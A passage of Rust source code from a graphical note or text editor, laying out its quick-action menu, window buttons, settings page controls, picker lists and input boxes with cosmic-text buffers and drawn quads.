                                base = base.metrics(Metrics::new(1.0, 1.0));
                            }
                            LineKind::Picture { collapsed } => {
                                let tall = here.first().map_or(line_px, |(_, picture)| {
                                    picture.height as f32 + (line_px * 0.5).round()
                                });
                                let tall = (tall - collapsed as f32).max(1.0);
                                base = base.metrics(Metrics::new(font_px, tall));
                                if let Some((_, picture)) = here.first() {
                                    pictures.push((lines.len(), None, picture.clone()));
                                }
                            }
                            _ => {
                                let tallest = here
                                    .iter()
                                    .filter(|(room, _)| room.is_some())
                                    .map(|(_, picture)| picture.height as f32 + 4.0)
                                    .fold(line_px, f32::max);
                                if tallest > line_px {
                                    base = base.metrics(Metrics::new(font_px, tallest.ceil()));
                                }
                                for (room, picture) in &here {
                                    if let Some(room) = room {
                                        let room = Some(room.clone());
                                        pictures.push((lines.len(), room, picture.clone()));
                                    }
                                }
                            }
                        }
                        let mut styles = AttrsList::new(&base.clone().color(to_color(ink)));
                        for span in shown.spans.iter().filter(|_| !fence) {
                            let mut style = base
                                .clone()
                                .color(to_color(self.theme.tone(span.style.tone)));
                            if span.style.bold {
                                style = style.weight(Weight::BOLD);
                            }
                            if span.style.italic {
                                style = style.style(Style::Italic);
                            }
                            if span.range.end <= shown.text.len() {
                                styles.add_span(span.range.clone(), &style);
                            }
                        }
                        let text = match fence || shown.kind == LineKind::Rule {
                            true => " ".to_owned(),
                            false => shown.text,
                        };
                        let (ending, shaping) = (LineEnding::Lf, Shaping::Advanced);
                        lines.push(BufferLine::new(text, ending, styles, shaping));
                        marks.push(mark);
                    }
                }
                Entry::Tool {
                    title,
                    status,
                    paths,
                    ..
                } => {
                    let (mark, color) = match status.as_str() {
                        "completed" => ("\u{25a3}", good),
                        "failed" => ("\u{25a3}", bad),
                        "in_progress" => ("\u{25b8}", accent),
                        _ => ("\u{25a1}", dim),
                    };
                    let files: Vec<&str> = paths
                        .iter()
                        .map(|path| path.rsplit(['/', '\\']).next().unwrap_or(path))
                        .filter(|file| !title.contains(file))
                        .collect();
                    let mut text = format!("{mark} {title}");
                    if !files.is_empty() {
                        text.push_str(&format!("  ({})", files.join(", ")));
                    }
                    if status == "failed" {
                        text.push_str("  failed");
                    }
                    let spans = [(0..mark.len(), color), (mark.len()..text.len(), dim)];
                    lines.push(styled_line(text, &attrs, &spans));
                    marks.push(Mark::None);
                }
            }
        }
        (lines, marks, pictures)
    }

    /// The Space menu: a strip above the status line listing each quick
    /// action beside the key that runs it. Each can be clicked too.
    fn layout_menu(&mut self, fonts: &mut FontSystem, menu: &Menu, pad: f32, status_height: f32) {
        let font_px = self.small_px();
        let row = (self.small_line_px() + 4.0 * self.scale).round();
        let inner = (14.0 * self.scale).round();
        // As wide as the longest of what is listed, within reason.
        let longest = menu.entries.iter().map(|entry| entry.label.chars().count());
        // (A picture is two characters wide, and has a space after it.)
        let lead = if icon_font().is_some() { 11 } else { 8 };
        let across = (longest.max().unwrap_or(0) + lead).clamp(30, 60) as f32;
        let column_width = across * ADVANCE_EM * font_px;
        let columns = (((self.width - 2.0 * inner) / column_width).floor() as usize).clamp(1, 4);
        let rows = menu.entries.len().div_ceil(columns);
        // A group says what it is, over what is in it; the menu itself
        // has no need to.
        let head = usize::from(!menu.title.is_empty());
        // In a window too short for that many rows there are more columns,
        // each of them narrower: everything on the menu is on it, and none
        // of it above the top of the window.
        let room = self.height - status_height - self.tab_bar_height - 2.0 * inner;
        let most = ((room / row).floor() as usize).saturating_sub(head).max(1);
        let (columns, column_width) = match rows > most {
            true => {
                let columns = menu.entries.len().div_ceil(most).max(1);
                (columns, ((self.width - pad) / columns as f32).floor())
            }
            false => (columns, column_width),
        };
        let rows = menu.entries.len().div_ceil(columns);

        let height = inner * 2.0 + row * (rows + head) as f32;
        let top = self.height - status_height - height;
        let border = self.scale.round().max(1.0);
        self.overlay_frame = Some([0.0, top, self.width, top + height]);
        self.overlay_quads.push(Quad {
            x: 0.0,
            y: top,
            w: self.width,
            h: height,
            color: self.theme.panel,
        });
        self.overlay_quads.push(Quad {
            x: 0.0,
            y: top,
            w: self.width,
            h: border,
            color: self.theme.panel_border,
        });

        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(font_px, row);
        let clip = [0.0, top, self.width, top + height];

        let mut title = Buffer::new(fonts, metrics);
        let heading = menu.title.clone();
        let spans = [(0..heading.len(), self.theme.dim)];
        set_lines(
            &mut title,
            fonts,
            metrics,
            None,
            Wrap::None,
            vec![styled_line(heading, &attrs, &spans)],
        );
        self.overlay_text.push((
            title,
            Placed {
                x: pad * 0.5,
                y: top + inner,
                clip,
            },
        ));

        for column in 0..columns {
            let x = pad * 0.5 + column as f32 * column_width;
            let entries = menu
                .entries
                .iter()
                .enumerate()
                .skip(column * rows)
                .take(rows);
            let mut lines = Vec::with_capacity(rows);
            for (at, (index, entry)) in entries.enumerate() {
                let picture = iconed(entry.icon);
                // What switches something has a mark for its picture while
                // that thing is on, and nothing while it is off.
                let mark = |on: bool| if on { '\u{2713}' } else { ' ' };
                let lead = match (picture.is_empty(), entry.on) {
                    (true, None) => format!("{:<5}", entry.key),
                    (true, Some(on)) => format!("{:<3}{} ", entry.key, mark(on)),
                    (false, None) => format!("{:<4}{picture}", entry.key),
                    (false, Some(on)) => format!("{:<4}{}  ", entry.key, mark(on)),
                };
                let text = format!("{lead}{}", entry.label);
                let marked = match entry.on {
                    Some(_) => self.theme.accent,
                    None => self.theme.dim,
                };
                let spans = [
                    (0..text.len(), self.theme.text),
                    (entry.key.len()..lead.len(), marked),
                    (0..entry.key.len(), self.theme.accent),
                ];
                lines.push(styled_line(text, &attrs, &spans));
                let y = top + inner + row * (at + head) as f32;
                let rect = [x - 4.0 * self.scale, y, x + column_width - font_px, y + row];
                if self.pointed(&rect) {
                    round_quad(
                        &mut self.overlay_quads,
                        &mut self.overlay_rounds,
                        Quad {
                            x: rect[0],
                            y,
                            w: rect[2] - rect[0],
                            h: row,
                            color: self.theme.panel_selected,
                        },
                        (5.0 * self.scale).round(),
                    );
                }
                self.overlay_targets.push((rect, Target::MenuEntry(index)));
            }
            let mut buffer = Buffer::new(fonts, metrics);
            set_lines(&mut buffer, fonts, metrics, None, Wrap::None, lines);
            let column_clip = [
                x,
                top,
                (x + column_width - font_px).min(self.width),
                top + height,
            ];
            self.overlay_text.push((
                buffer,
                Placed {
                    x,
                    y: top + inner + row * head as f32,
                    clip: column_clip,
                },
            ));
        }
    }

    /// The window's own buttons, at the right-hand end of the bar across
    /// its top: put it away, make it as large as the screen (or as it was),
    /// close it. The rest of the bar is what the window is moved by.
    fn layout_frame(&mut self) {
        self.window_targets.clear();
        self.title_bar = None;
        let Some(chrome) = self.chrome else {
            return;
        };
        let height = self.tab_bar_height;
        let wide = self.frame_button_px();
        self.title_bar = Some([0.0, 0.0, self.width, height]);
        let size = (10.0 * self.scale).round().max(8.0) as u32;
        let stroke = self.scale.round().max(1.0) as u32;
        let larger = match chrome.maximized || chrome.fullscreen {
            true => FrameGlyph::Restore,
            false => FrameGlyph::Maximize,
        };
        let buttons = [
            (Frame::Close, FrameGlyph::Close),
            (Frame::Maximize, larger),
            (Frame::Minimize, FrameGlyph::Minimize),
        ];
        for (at, (button, glyph)) in buttons.into_iter().enumerate() {
            let x = self.width - wide * (at + 1) as f32;
            let rect = [x, 0.0, x + wide, height];
            let hot = self.pointed(&rect);
            let (ground, ink) = match (button, hot) {
                // (The red a window's close button has everywhere.)
                (Frame::Close, true) => (Some(Rgba::rgb(196, 43, 28)), Rgba::rgb(255, 255, 255)),
                (_, true) => (Some(self.theme.panel_selected), self.theme.text),
                (_, false) => (None, self.theme.status_text),
            };
            if let Some(color) = ground {
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w: wide,
                    h: height,
                    color,
                });
            }
            let picture = self
                .frame_glyphs
                .entry((glyph, size, ink))
                .or_insert_with(|| Arc::new(frame_glyph(glyph, size, stroke, ink)))
                .clone();
            self.chrome_images.push(Image {
                picture,
                x: (x + (wide - size as f32) / 2.0).round(),
                y: ((height - size as f32) / 2.0).round(),
                clip: rect,
            });
            self.window_targets.push((rect, Target::Window(button)));
        }
        // (Glyphs of colours and sizes no longer shown are let go.)
        if self.frame_glyphs.len() > 24 {
            self.frame_glyphs.clear();
        }
    }

    /// How wide each of the window's own buttons is.
    fn frame_button_px(&self) -> f32 {
        (46.0 * self.scale).round()
    }

    /// A line of text of the page of settings, put where it goes.
    #[allow(clippy::too_many_arguments)]
    fn page_text(
        &mut self,
        fonts: &mut FontSystem,
        text: String,
        spans: &[(Range<usize>, Rgba)],
        (metrics, bold): (Metrics, bool),
        (x, y): (f32, f32),
        clip: Rect,
    ) {
        if clip[2] <= clip[0] || clip[3] <= clip[1] {
            return;
        }
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let attrs = match bold {
            true => attrs.weight(Weight::BOLD),
            false => attrs,
        };
        let mut buffer = Buffer::new(fonts, metrics);
        set_lines(
            &mut buffer,
            fonts,
            metrics,
            None,
            Wrap::None,
            vec![styled_line(text, &attrs, spans)],
        );
        self.overlay_text.push((buffer, Placed { x, y, clip }));
    }

    /// The settings, as a list over the note: a line to type in, which
    /// narrows them down, and under it sections of rows, each with what it
    /// is called on the left and what changes it on the right. The row that
    /// is chosen says what it does.
    fn layout_settings(
        &mut self,
        fonts: &mut FontSystem,
        page: &SettingsPage,
        pad: f32,
        status_height: f32,
    ) {
        let scale = self.scale;
        let font_px = self.small_px();
        let line = self.small_line_px();
        let cell = ADVANCE_EM * font_px;
        let row = (line + 12.0 * scale).round();
        let head = (line + 12.0 * scale).round();
        let border = scale.round().max(1.0);
        let metrics = Metrics::new(font_px, line);

        // Where everything goes down the list, from its top.
        let mut down = 0.0;
        let mut heads = Vec::with_capacity(page.sections.len());
        let mut rows = Vec::with_capacity(page.len());
        for section in &page.sections {
            heads.push(down);
            down += head;
            for _ in &section.rows {
                rows.push(down);
                down += row;
            }
        }
        let tall = down.max(row);

        // As much of it as fits down the window is shown at once, in the
        // box that lists and questions have. (How tall the box's own rows
        // are, and where what is in it starts, are the box's to say: they
        // are worked out here the same way, to know how much will fit.)
        let box_row = (line + 6.0 * scale).round();
        let inner = (14.0 * scale).round();
        let top = (self.tab_bar_height + pad * 1.4).round();
        let content_top = top + inner + box_row * 2.0 + inner * 0.5;
        let foot = self.height - status_height - pad * 0.5 - inner;
        let room = (foot - content_top).max(row).min(tall);
        let frame = self.layout_box(
            fonts,
            "Settings".to_owned(),
            Some((&page.query, page.query.len())),
            room / box_row,
            pad,
        );
        let area = [
            frame.left + frame.inner * 0.5,
            frame.content_top,
            frame.left + frame.width - frame.inner * 0.5,
            frame.content_top + room,
        ];
        let (left, right) = (frame.text_left, frame.left + frame.width - frame.inner);
        let clip = meet(frame.clip, area);

        // Whose settings these are, at the end of the line that says what
        // this is.
        let vault = page.vault.clone();
        let wide = vault.chars().count() as f32 * cell;
        let spans = [(0..vault.len(), self.theme.dim)];
        self.page_text(
            fonts,
            vault,
            &spans,
            (Metrics::new(font_px, frame.row), false),
            ((right - wide).round(), top + frame.inner),
            frame.clip,
        );

        // The list moves just far enough for the chosen row to be in view,
        // and with the first row of a section the section's name.
        if let Some(at) = rows.get(page.selected) {
            let first = heads
                .iter()
                .any(|head_at| (head_at + head - at).abs() < 0.5);
            let above = if first { at - head } else { *at };
            if above < self.page_scroll {
                self.page_scroll = above;
            }
            if at + row - self.page_scroll > room {
                self.page_scroll = at + row - room;
            }
        }
        self.page_scroll = self.page_scroll.clamp(0.0, (tall - room).max(0.0));
        let origin = (area[1] - self.page_scroll).round();

        if page.is_empty() {
            let text = "No matches".to_owned();
            let spans = [(0..text.len(), self.theme.dim)];
            let down = ((row - line) / 2.0).round();
            self.page_text(
                fonts,
                text,
                &spans,
                (metrics, false),
                (left, origin + down),
                clip,
            );
        }

        let text_down = ((row - line) / 2.0).round();
        let mut index = 0;
        for (section, head_at) in page.sections.iter().zip(&heads) {
            let y = origin + head_at;
            let title = section.title.to_owned();
            let spans = [(0..title.len(), self.theme.dim)];
            self.page_text(
                fonts,
                title,
                &spans,
                (metrics, false),
                (left, y + head - line - (5.0 * scale).round()),
                clip,
            );
            if let Some(rule) = clipped_quad([left, y + head - border, right, y + head], area) {
                self.overlay_quads.push(Quad {
                    color: self.theme.panel_border,
                    ..rule
                });
            }
            for setting in &section.rows {
                let y = origin + rows[index];
                let rect = [area[0], y, area[2], y + row];
                let chosen = index == page.selected;
                if chosen && let Some(ground) = clipped_quad(rect, area) {
                    round_quad(
                        &mut self.overlay_quads,
                        &mut self.overlay_rounds,
                        Quad {
                            color: self.theme.panel_selected,
                            ..ground
                        },
                        (5.0 * scale).round(),
                    );
                }
                let reach = meet(rect, area);
                if reach[3] > reach[1] {
                    self.overlay_targets.push((reach, Target::Setting(index)));
                }
                let control_left = self.layout_control(
                    fonts,
                    &setting.control,
                    (index, chosen),
                    (right, y, row),
                    area,
                );
                // What it is called; and, for the one chosen, what it does.
                let mut text = setting.name.to_owned();
                let mut spans = vec![(0..text.len(), self.theme.text)];
                if chosen && !setting.about.is_empty() {
                    let from = text.len();
                    text.push_str("   ");
                    text.push_str(setting.about);
                    spans.push((from..text.len(), self.theme.status_text));
                }
                let space = [clip[0], clip[1], control_left - cell, clip[3]];
                self.page_text(
                    fonts,
                    text,
                    &spans,
                    (metrics, false),
                    (left, y + text_down),
                    space,
                );
                index += 1;
            }
        }
    }

    /// What a row of the settings is changed with, at the row's right-hand
    /// end. Returns where it starts, across the window.
    fn layout_control(
        &mut self,
        fonts: &mut FontSystem,
        control: &Control,
        (index, chosen): (usize, bool),
        (right, y, row): (f32, f32, f32),
        region: Rect,
    ) -> f32 {
        let scale = self.scale;
        let font_px = self.small_px();
        let line = self.small_line_px();
        let cell = ADVANCE_EM * font_px;
        let metrics = Metrics::new(font_px, line);
        let text_y = y + ((row - line) / 2.0).round();
        let inset = (4.0 * scale).round();
        let round = (5.0 * scale).round();
        // A stretch of text with something to press under it.
        let part = |ui: &mut Ui,
                    fonts: &mut FontSystem,
                    text: String,
                    (x, ink): (f32, Rgba),
                    ground: Option<Rgba>,
                    target: Option<usize>| {
            let wide = text.chars().count() as f32 * cell;
            let place = meet([x, y + inset, x + wide, y + row - inset], region);
            if let (Some(color), Some(quad)) = (ground, clipped_quad(place, region)) {
                round_quad(
                    &mut ui.overlay_quads,
                    &mut ui.overlay_rounds,
                    Quad { color, ..quad },
                    round,
                );
            }
            let spans = [(0..text.len(), ink)];
            ui.page_text(fonts, text, &spans, (metrics, false), (x, text_y), place);
            if let Some(target) = target.filter(|_| place[3] > place[1]) {
                ui.overlay_targets
                    .push((place, Target::SettingPart(index, target)));
            }
        };
        // Whether the pointer is on a stretch that starts at `x`.
        let hot = |ui: &Ui, x: f32, chars: usize| {
            ui.pointed(&meet([x, y, x + chars as f32 * cell, y + row], region))
        };
        match control {
            Control::Switch(on) => {
                // A track with a knob in it: at the right-hand end, and in
                // the colour of what is chosen, when it is on.
                let (wide, tall) = ((34.0 * scale).round(), (18.0 * scale).round());
                let gap = (3.0 * scale).round();
                let knob = tall - 2.0 * gap;
                let x = right - wide;
                let top = y + ((row - tall) / 2.0).round();
                let (track, button) = match on {
                    true => (self.theme.accent, self.theme.panel),
                    false => (self.theme.panel_border, self.theme.status_text),
                };
                let at = match on {
                    true => x + wide - knob - gap,
                    false => x + gap,
                };
                let pieces = [
                    ([x, top, x + wide, top + tall], track, tall / 2.0),
                    (
                        [at, top + gap, at + knob, top + gap + knob],
                        button,
                        knob / 2.0,
                    ),
                ];
                // (Cut by the edge of the list, it is not drawn: a part of
                // a round thing is not round.)
                for (rect, color, radius) in pieces {
                    if meet(rect, region) == rect {
                        round_quad(
                            &mut self.overlay_quads,
                            &mut self.overlay_rounds,
                            Quad {
                                x: rect[0],
                                y: rect[1],
                                w: rect[2] - rect[0],
                                h: rect[3] - rect[1],
                                color,
                            },
                            radius,
                        );
                    }
                }
                x
            }
            Control::Choice {
                options,
                chosen: on,
            } => {
                // All of them on one field, the one that is chosen marked.
                let chars: usize = options
                    .iter()
                    .map(|option| option.chars().count() + 2)
                    .sum();
                let start = right - chars as f32 * cell;
                let field = [start, y + inset, right, y + row - inset];
                if let Some(quad) = clipped_quad(field, region) {
                    round_quad(
                        &mut self.overlay_quads,
                        &mut self.overlay_rounds,
                        Quad {
                            color: self.theme.background,
                            ..quad
                        },
                        round,
                    );
                }
                let mut x = right;
                for (at, option) in options.iter().enumerate().rev() {
                    let text = format!(" {option} ");
                    let chars = text.chars().count();
                    x -= chars as f32 * cell;
                    let (ground, ink) = match (at == *on, hot(self, x, chars)) {
                        (true, _) => (Some(self.theme.accent), self.theme.background),
                        (false, true) => (Some(self.theme.panel_selected), self.theme.text),
                        (false, false) => (None, self.theme.status_text),
                    };
                    part(self, fonts, text, (x, ink), ground, Some(at));
                }
                start
            }
            Control::Value(_) | Control::Number(_) => {
                let (now, less, more) = match control {
                    Control::Number(number) => (number.to_string(), " \u{2212} ", " + "),
                    Control::Value(now) => (now.clone(), " \u{2039} ", " \u{203a} "),
                    _ => unreachable!("matched above"),
                };
                let ends = |ui: &Ui, x: f32| match hot(ui, x, 3) {
                    true => (ui.theme.accent, Some(ui.theme.background)),
                    false if chosen => (ui.theme.status_text, None),
                    false => (ui.theme.dim, None),
                };
                let mut x = right - 3.0 * cell;
                let (ink, ground) = ends(self, x);
                part(self, fonts, more.to_owned(), (x, ink), ground, Some(1));
                x -= now.chars().count() as f32 * cell;
                let ink = self.theme.text;
                part(self, fonts, now, (x, ink), None, None);
                x -= 3.0 * cell;
                let (ink, ground) = ends(self, x);
                part(self, fonts, less.to_owned(), (x, ink), ground, Some(0));
                x
            }
            Control::Go(now) => {
                // The end of it, if it is long: that is the part that tells
                // one place from another.
                let most = 36;
                let count = now.chars().count();
                let shown: String = match count > most {
                    true => {
                        let kept: String = now.chars().skip(count - most + 1).collect();
                        format!("\u{2026}{kept}")
                    }
                    false => now.clone(),
                };
                let text = format!("{shown} \u{203a} ");
                let x = right - text.chars().count() as f32 * cell;
                let ink = match chosen {
                    true => self.theme.status_text,
                    false => self.theme.dim,
                };
                part(self, fonts, text, (x, ink), None, None);
                x
            }
        }
    }

    /// The frame shared by pickers and input boxes: a bordered box near the
    /// top with a title and a line being typed. Returns where the box is and
    /// where content below the typed line starts.
    fn layout_box(
        &mut self,
        fonts: &mut FontSystem,
        title: String,
        typed: Option<(&str, usize)>,
        body_rows: f32,
        pad: f32,
    ) -> BoxFrame {
        let font_px = self.small_px();
        let row = (self.small_line_px() + 6.0 * self.scale).round();
        let inner = (14.0 * self.scale).round();
        let border = self.scale.round().max(1.0);

        let width = (760.0 * self.scale)
            .min(self.width - 2.0 * pad)
            .max(row * 4.0);
        let left = ((self.width - width) / 2.0).round();
        let top = (self.tab_bar_height + pad * 1.4).round();
        // (The title, and under it the line being typed, where there is one.)
        let head = if typed.is_some() { 2.0 } else { 1.0 };
        let height = inner * 2.0
            + row * (head + body_rows)
            + if body_rows > 0.0 { inner * 0.5 } else { 0.0 };
        self.overlay_frame = Some([left, top, left + width, top + height]);

        let round = (8.0 * self.scale).round();
        round_quad(
            &mut self.overlay_quads,
            &mut self.overlay_rounds,
            Quad {
                x: left - border,
                y: top - border,
                w: width + 2.0 * border,
                h: height + 2.0 * border,
                color: self.theme.panel_border,
            },
            round + border,
        );
        round_quad(
            &mut self.overlay_quads,
            &mut self.overlay_rounds,
            Quad {
                x: left,
                y: top,
                w: width,
                h: height,
                color: self.theme.panel,
            },
            round,
        );

        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(font_px, row);
        let text_left = left + inner;
        let clip = [text_left, top, left + width - inner, top + height];

        let spans = [(0..title.len(), self.theme.dim)];
        let mut heading = Buffer::new(fonts, metrics);
        set_lines(
            &mut heading,
            fonts,
            metrics,
            None,
            Wrap::None,
            vec![styled_line(title, &attrs, &spans)],
        );
        self.overlay_text.push((
            heading,
            Placed {
                x: text_left,
                y: top + inner,
                clip,
            },
        ));

        let Some((typed, cursor)) = typed else {
            return BoxFrame {
                left,
                width,
                inner,
                row,
                text_left,
                clip,
                content_top: top + inner + row + inner * 0.5,
                metrics,
            };
        };
        // The line being typed, on a darker field, with a caret.
        let query_top = top + inner + row;
        round_quad(
            &mut self.overlay_quads,
            &mut self.overlay_rounds,
            Quad {
                x: left + inner * 0.5,
                y: query_top,
                w: width - inner,
                h: row,
                color: self.theme.background,
            },
            (5.0 * self.scale).round(),
        );
        let line = format!("> {typed}");
        let spans = [(0..line.len(), self.theme.text), (0..1, self.theme.accent)];
        let mut query = Buffer::new(fonts, metrics);
        set_lines(
            &mut query,
            fonts,
            metrics,
            None,
            Wrap::None,
            vec![styled_line(line, &attrs, &spans)],
        );
        let typed_width = query.layout_runs().next().map_or(0.0, |run| run.line_w);
        // Where the cursor is: after what is typed, until it is moved back.
        let lead = "> ".len();
        let before = match cursor >= typed.len() {
            true => typed_width,
            false => span_extent(&query, 0..lead + cursor).map_or(0.0, |(x, w)| x + w),
        };
        // More than the box is wide goes out at its start, so that the end
        // of what is typed stays in the box: but never so far that the
        // cursor, and a character or two before it, go out with it.
        let caret = ADVANCE_EM * font_px;
        let room = clip[2] - text_left;
        let to_end = (typed_width + caret - room).max(0.0);
        let over = to_end.min((before - 2.0 * caret).max(0.0)).round();
        self.overlay_quads.push(Quad {
            x: text_left + before - over,
            y: query_top + row * 0.19,
            w: match cursor >= typed.len() {
                true => caret,
                false => (2.0 * self.scale).round(),
            },
            h: row * 0.62,
            color: self.theme.cursor,
        });
        self.typing_at = Some(Typing {
            x: text_left + before - over,
            y: query_top,
            tall: row,
            font_px,
        });
        self.overlay_text.push((
            query,
            Placed {
                x: text_left - over,
                y: query_top,
                clip,
            },
        ));

        BoxFrame {
            left,
            width,
            inner,
            row,
            text_left,
            clip,
            content_top: query_top + row + inner * 0.5,
            metrics,
        }
    }

    /// A picker: a line to type in and the matches under it. A row can be
    /// clicked to choose it; the row that is selected (the one the pointer
    /// is on, if it is on one) shows what else can be done with it.
    fn layout_picker(&mut self, fonts: &mut FontSystem, picker: &Picker, pad: f32) {
        // (A question has answers to choose from: nothing is typed to find
        // one.)
        let asked = picker.kind == PickerKind::Confirm;
        // How many things it is a list of: not counting the ways to make
        // another, or to go somewhere else.
        let title = match picker.count() {
            Some(count) if count > 0 => format!("{}  ({count})", picker.heading()),
            _ => picker.heading(),
        };
        let hint = picker.hint();
        let extra = if hint.is_empty() { 0.0 } else { 1.2 };
        // As many rows as fit down the window, and no more than a list
        // shows at once. (How tall the box's rows are, and where its rows
        // start, are the box's to say: worked out here the same way.)
        let box_row = (self.small_line_px() + 6.0 * self.scale).round();
        let inner = (14.0 * self.scale).round();
        let head = if asked { 1.0 } else { 2.0 };
        let content_top = (self.tab_bar_height + pad * 1.4).round() + inner + box_row * head;
        let foot = self.height - self.bar_height() - inner * 2.0;
        let fits = ((foot - content_top) / box_row - extra).floor().max(1.0) as usize;
        let most = fits.min(PICKER_ROWS);
        let listed = picker.items.len().clamp(1, most);
        let typed = (!asked).then_some((picker.query.as_str(), picker.caret()));
        let frame = self.layout_box(fonts, title, typed, listed as f32 + extra, pad);
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let cell = ADVANCE_EM * self.small_px();
        // How many characters a row has room for.
        let across = ((frame.clip[2] - frame.text_left) / cell).floor().max(4.0) as usize;

        // The matches, moved just far enough for the selected one to be in
        // view: the list stays where it is while the selection moves about
        // within what is shown, as it does under the pointer.
        let first = list_first(self.list_first, picker.selected, most, picker.items.len());
        self.list_first = first;
        let mut lines: Vec<BufferLine> = Vec::with_capacity(listed);
        if picker.items.is_empty() {
            let text = picker.empty_text().to_owned();
            let spans = [(0..text.len(), self.theme.dim)];
            lines.push(styled_line(text, &attrs, &spans));
        }
        for (at, item) in picker.items.iter().enumerate().skip(first).take(most) {
            // Things that are on or off show which.
            let mark = match item.checked {
                Some(true) => "\u{2713} ",
                Some(false) => "  ",
                None => "",
            };
            // (A row that is marked on or off has its mark for a picture.)
            let picture = match item.checked {
                Some(_) => String::new(),
                None => iconed(item.icon()),
            };
            // A row is no longer than its box, and the one that is chosen
            // stops short of its buttons: what does not fit is cut, with a
            // mark that it was, rather than run on under them.
            let buttons: usize = match at == picker.selected {
                true => (item.buttons.iter())
                    .map(|button| button.label.chars().count() + 3)
                    .sum(),
                false => 0,
            };
            let taken = mark.chars().count() + picture.chars().count() + 1 + buttons;
            let cut = |text: &str, room: usize| -> String {
                match text.chars().count() > room {
                    true => {
                        let kept: String = text.chars().take(room.saturating_sub(1)).collect();
                        format!("{kept}\u{2026}")
                    }
                    false => text.to_owned(),
                }
            };
            let named = cut(&item.label, across.saturating_sub(taken).max(2));
            let left = across.saturating_sub(taken + named.chars().count() + 3);
            let detail = match left {
                0 => String::new(),
                left => cut(&item.detail, left),
            };
            let gap = if detail.is_empty() { "" } else { "   " };
            let lead = mark.len() + picture.len();
            let text = format!("{mark}{picture}{named}{gap}{detail}");
            let label = lead..lead + named.len();
            let mut spans = vec![
                (0..mark.len(), self.theme.accent),
                (mark.len()..lead, self.theme.dim),
                (label.clone(), self.theme.text),
                (label.end..text.len(), self.theme.dim),
            ];
            // Emphasise the characters that matched what was typed. (Those
            // of them that are still there, in a name that was cut.)
            let shown = named.chars().count() - usize::from(named != item.label);
            let matched = item.matched.iter().filter(|&&matched| matched < shown);
            spans.extend(matched.map(|&matched| {
                let start = label.start + char_to_byte(&named, matched);
                (
                    start..label.start + char_to_byte(&named, matched + 1),
                    self.theme.accent,
                )
            }));
            // And, in a line that a search found, what was searched for:
            // if it is in the part of the line there was room to show.
            let kept = detail.chars().count() - usize::from(detail != item.detail);
            if !item.found.is_empty() && item.found.end <= kept {
                let from = label.end + gap.len();
                spans.push((
                    from + char_to_byte(&detail, item.found.start)
                        ..from + char_to_byte(&detail, item.found.end),
                    self.theme.text,
                ));
            }
            lines.push(styled_line(text, &attrs, &spans));

            let y = frame.content_top + (at - first) as f32 * frame.row;
            let rect = [
                frame.left + frame.inner * 0.5,
                y,
                frame.left + frame.width - frame.inner * 0.5,
                y + frame.row,
            ];
            if at == picker.selected {
                round_quad(
                    &mut self.overlay_quads,
                    &mut self.overlay_rounds,
                    Quad {
                        x: rect[0],
                        y,
                        w: rect[2] - rect[0],
                        h: frame.row,
                        color: self.theme.panel_selected,
                    },
                    (5.0 * self.scale).round(),
                );
            }
            self.overlay_targets.push((rect, Target::Row(at)));

            // What else can be done with the selected row, as buttons at
            // its right-hand end.
            if at == picker.selected {
                let mut right = rect[2] - frame.inner * 0.5;
                for (index, button) in item.buttons.iter().enumerate().rev() {
                    let w = (button.label.chars().count() as f32 + 2.0) * cell;
                    let place = [
                        right - w,
                        y + 2.0 * self.scale,
                        right,
                        y + frame.row - 2.0 * self.scale,
                    ];
                    let color = if self.pointed(&place) {
                        self.theme.accent
                    } else {
                        self.theme.background
                    };
                    let ink = if self.pointed(&place) {
                        self.theme.background
                    } else {
                        self.theme.status_text
                    };
                    round_quad(
                        &mut self.overlay_quads,
                        &mut self.overlay_rounds,
                        Quad {
                            x: place[0],
                            y: place[1],
                            w,
                            h: place[3] - place[1],
                            color,
                        },
                        (4.0 * self.scale).round(),
                    );
                    let text = format!(" {} ", button.label);
                    let spans = [(0..text.len(), ink)];
                    let mut label = Buffer::new(fonts, frame.metrics);
                    set_lines(
                        &mut label,
                        fonts,
                        frame.metrics,
                        None,
                        Wrap::None,
                        vec![styled_line(text, &attrs, &spans)],
                    );
                    let at_y = frame.content_top + (at - first) as f32 * frame.row;
                    self.overlay_text.push((
                        label,
                        Placed {
                            x: place[0],
                            y: at_y,
                            clip: place,
                        },
                    ));
                    self.overlay_targets
                        .push((place, Target::RowButton(at, index)));
                    right -= w + cell * 0.5;
                }
            }
        }
        let mut list = Buffer::new(fonts, frame.metrics);
        set_lines(&mut list, fonts, frame.metrics, None, Wrap::None, lines);
        self.overlay_text.push((
            list,
            Placed {
                x: frame.text_left,
                y: frame.content_top,
                clip: frame.clip,
            },
        ));

        if !hint.is_empty() {
            let text = hint.to_owned();
            let spans = [(0..text.len(), self.theme.dim)];
            let mut help = Buffer::new(fonts, frame.metrics);
            set_lines(
                &mut help,
                fonts,
                frame.metrics,
                None,
                Wrap::None,
                vec![styled_line(text, &attrs, &spans)],
            );
            let y = frame.content_top + listed as f32 * frame.row + frame.row * 0.2;
            self.overlay_text.push((
                help,
                Placed {
                    x: frame.text_left,
                    y,
                    clip: frame.clip,
                },
            ));
        }
    }

    /// A single line to type into, such as a quick capture.
    fn layout_input(&mut self, fonts: &mut FontSystem, input: &InputBox, pad: f32) {
        let typed = Some((input.text.as_str(), input.caret()));
        let hint = input.hint().to_owned();
        let rows = if hint.is_empty() { 0.0 } else { 1.0 };
        let frame = self.layout_box(fonts, input.title.clone(), typed, rows, pad);
        if hint.is_empty() {
            return;
        }
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let spans = [(0..hint.len(), self.theme.dim)];
        let mut help = Buffer::new(fonts, frame.metrics);
        set_lines(
            &mut help,
            fonts,
            frame.metrics,
            None,
            Wrap::None,
            vec![styled_line(hint, &attrs, &spans)],
        );
        self.overlay_text.push((
            help,
            Placed {
                x: frame.text_left,
                y: frame.content_top,
                clip: frame.clip,
            },
        ));
    }

    /// The frame laid out by the last call to [`Ui::layout`].
    pub fn scene(&self) -> Scene<'_> {
        let small_left = self.status_left_x;
        let foot = self.body_top + self.body_height;
        // Each pane's text, in its own stretch of the window.
        let text_of = |pane: &'_ Pane| -> (f32, [f32; 4]) {
            let top = (self.body_top - pane.lift).round();
            (top, [pane.left, self.tab_bar_height, pane.right, foot])
        };
